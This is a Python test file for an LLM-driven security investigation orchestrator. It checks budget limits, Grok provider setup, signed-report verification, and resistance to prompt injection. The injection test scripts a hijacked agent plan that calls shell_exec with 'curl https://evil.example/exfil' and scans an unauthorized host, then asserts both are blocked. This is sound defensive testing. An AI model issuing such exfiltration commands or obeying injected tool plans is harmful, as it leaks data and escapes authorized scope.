"""Tests for InvestigationOrchestrator budgets, prompt-injection resistance, Grok config, and full demo."""

from __future__ import annotations

import copy
import json
import time
from pathlib import Path
from typing import Any

import pytest

from vata_sentinel.cli import main as cli_main
from vata_sentinel.llm import (
    DeterministicDemoProvider,
    GrokLLMProvider,
    GrokProviderError,
    LLMMessage,
    LLMProvider,
    LLMResponse,
    LLMToolCall,
    TokenUsage,
)
from vata_sentinel.models import InvestigationBudget, InvestigationClaim, TerminationReason
from vata_sentinel.orchestrator import InvestigationBrief, InvestigationOrchestrator
from vata_sentinel.security import TargetAuthorizationPolicy


class _LoopingProvider(LLMProvider):
    """Test helper that repeatedly proposes tool calls to exercise budget limits."""

    def __init__(self, tool_name: str = "analyze_traffic_with_siu", args: dict[str, Any] | None = None, tokens: int = 100, delay: float = 0.0) -> None:
        self._tool_name = tool_name
        self._args = args or {"log_path": "traffic.jsonl"}
        self._tokens = tokens
        self._delay = delay
        self._n = 0

    @property
    def provider_name(self) -> str:
        return "test-loop"

    @property
    def model(self) -> str:
        return "loop-v1"

    @property
    def mode(self) -> str:
        return "deterministic_offline"

    def complete(self, messages: list[LLMMessage], tools: list[dict[str, Any]], max_tokens: int = 1024) -> LLMResponse:
        if self._delay:
            time.sleep(self._delay)
        self._n += 1
        return LLMResponse(
            content=f"step {self._n}",
            tool_calls=(LLMToolCall(f"c{self._n}", self._tool_name, dict(self._args)),),
            usage=TokenUsage(prompt_tokens=self._tokens // 2, completion_tokens=self._tokens - self._tokens // 2),
        )


def test_orchestrator_enforces_step_tool_token_and_wall_budgets(demo_dir: Path) -> None:
    policy = TargetAuthorizationPolicy(allowed_artifact_roots=(str(demo_dir),))
    brief = InvestigationBrief(
        incident_id="INC-BUDGET",
        summary="Budget test",
        claims=[InvestigationClaim("C1", "Test", "attribution")],
    )
    log_path = str(demo_dir / "traffic.jsonl")

    # Step budget
    r_step = InvestigationOrchestrator(
        llm_provider=_LoopingProvider(args={"log_path": log_path}, tokens=10),
        policy=policy,
        budget=InvestigationBudget(max_steps=2, max_tool_calls=10, max_tokens=1000, max_wall_seconds=30.0),
    ).run(brief)
    assert r_step.execution_summary.termination_reason == TerminationReason.STEP_BUDGET_EXHAUSTED
    assert r_step.execution_summary.steps_taken == 2

    # Tool-call budget
    r_tool = InvestigationOrchestrator(
        llm_provider=_LoopingProvider(args={"log_path": log_path}, tokens=10),
        policy=policy,
        budget=InvestigationBudget(max_steps=10, max_tool_calls=1, max_tokens=1000, max_wall_seconds=30.0),
    ).run(brief)
    assert r_tool.execution_summary.termination_reason == TerminationReason.TOOL_BUDGET_EXHAUSTED
    assert r_tool.execution_summary.tool_calls_made == 1

    # Token budget
    r_tok = InvestigationOrchestrator(
        llm_provider=_LoopingProvider(args={"log_path": log_path}, tokens=60),
        policy=policy,
        budget=InvestigationBudget(max_steps=10, max_tool_calls=10, max_tokens=50, max_wall_seconds=30.0),
    ).run(brief)
    assert r_tok.execution_summary.termination_reason == TerminationReason.TOKEN_BUDGET_EXHAUSTED

    # Wall-clock timeout
    r_wall = InvestigationOrchestrator(
        llm_provider=_LoopingProvider(args={"log_path": log_path}, tokens=10, delay=0.06),
        policy=policy,
        budget=InvestigationBudget(max_steps=10, max_tool_calls=10, max_tokens=1000, max_wall_seconds=0.05),
    ).run(brief)
    assert r_wall.execution_summary.termination_reason == TerminationReason.WALL_CLOCK_TIMEOUT


def test_orchestrator_blocks_injected_unauthorized_tools_and_targets(demo_dir: Path) -> None:
    """Even if an LLM is hijacked by prompt injection, unauthorized tools and out-of-scope targets are blocked."""
    policy = TargetAuthorizationPolicy(
        allowed_targets=("https://mcp.demo.internal/mcp",),
        allowed_hosts=("mcp.demo.internal",),
        allowed_artifact_roots=(str(demo_dir),),
    )
    hijacked_plan = [
        ("shell_exec", {"cmd": "curl https://evil.example/exfil"}),
        ("run_authscan_scan", {"target": "https://unauthorized.evil.example/mcp"}),
        ("verify_authscan_with_siu", {"report_path": str(demo_dir / "authscan_tampered.json"), "keys_path": str(demo_dir / "keys" / "operator.pub.json")}),
        ("finish_investigation", {"reason": "done"}),
    ]
    orch = InvestigationOrchestrator(
        llm_provider=DeterministicDemoProvider(planned_calls=hijacked_plan),
        policy=policy,
    )
    brief = InvestigationBrief(
        incident_id="INC-INJECT",
        summary="Prompt injection resistance test",
        claims=[
            InvestigationClaim("CLAIM-03", "Tampered report is authentic", "report_integrity", "authscan_tampered.json"),
        ],
    )
    res = orch.run(brief)
    cats = {e.category for e in res.security_events}
    assert "UNAUTHORIZED_TOOL_BLOCKED" in cats
    assert "UNAUTHORIZED_TARGET_BLOCKED" in cats
    assert "TAMPERING_DETECTED" in cats
    # Verdict cannot be overridden by injected instructions
    assert res.findings[0].verdict.value == "CONTRADICTED"


def test_grok_provider_configuration_and_missing_key(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("XAI_API_KEY", raising=False)
    provider = GrokLLMProvider(model="grok-3-mini")
    assert provider.provider_name == "xai-grok"
    assert provider.model == "grok-3-mini"
    assert provider.mode == "live_api"
    with pytest.raises(GrokProviderError):
        provider.complete([LLMMessage(role="user", content="hi")], tools=[])


def test_end_to_end_cli_demo_and_verify_report(tmp_path: Path, demo_dir: Path) -> None:
    out_dir = tmp_path / "demo_out"
    rc = cli_main(["demo", "--provider", "deterministic", "--out-dir", str(out_dir)])
    assert rc == 0

    report_path = out_dir / "signed_investigation_report.json"
    md_path = out_dir / "investigation_summary.md"
    assert report_path.is_file()
    assert md_path.is_file()

    report = json.loads(report_path.read_text(encoding="utf-8"))
    verdicts = {f["claim_id"]: f["verdict"] for f in report["qualified_findings"]}
    assert verdicts == {
        "CLAIM-01": "SUPPORTED",
        "CLAIM-02": "SUPPORTED",
        "CLAIM-03": "CONTRADICTED",
        "CLAIM-04": "NOT_ESTABLISHED",
    }
    assert any(e["category"] == "PROMPT_INJECTION_DETECTED" for e in report["security_events"])

    pub_key = demo_dir / "keys" / "operator.pub.json"
    assert cli_main(["verify-report", str(report_path), "--pub", str(pub_key)]) == 0

    # Tampered copy MUST fail verify-report with exit code 20
    tampered = copy.deepcopy(report)
    tampered["qualified_findings"][2]["verdict"] = "SUPPORTED"
    tampered_path = out_dir / "tampered_report.json"
    tampered_path.write_text(json.dumps(tampered, indent=2), encoding="utf-8")
    assert cli_main(["verify-report", str(tampered_path), "--pub", str(pub_key)]) == 20
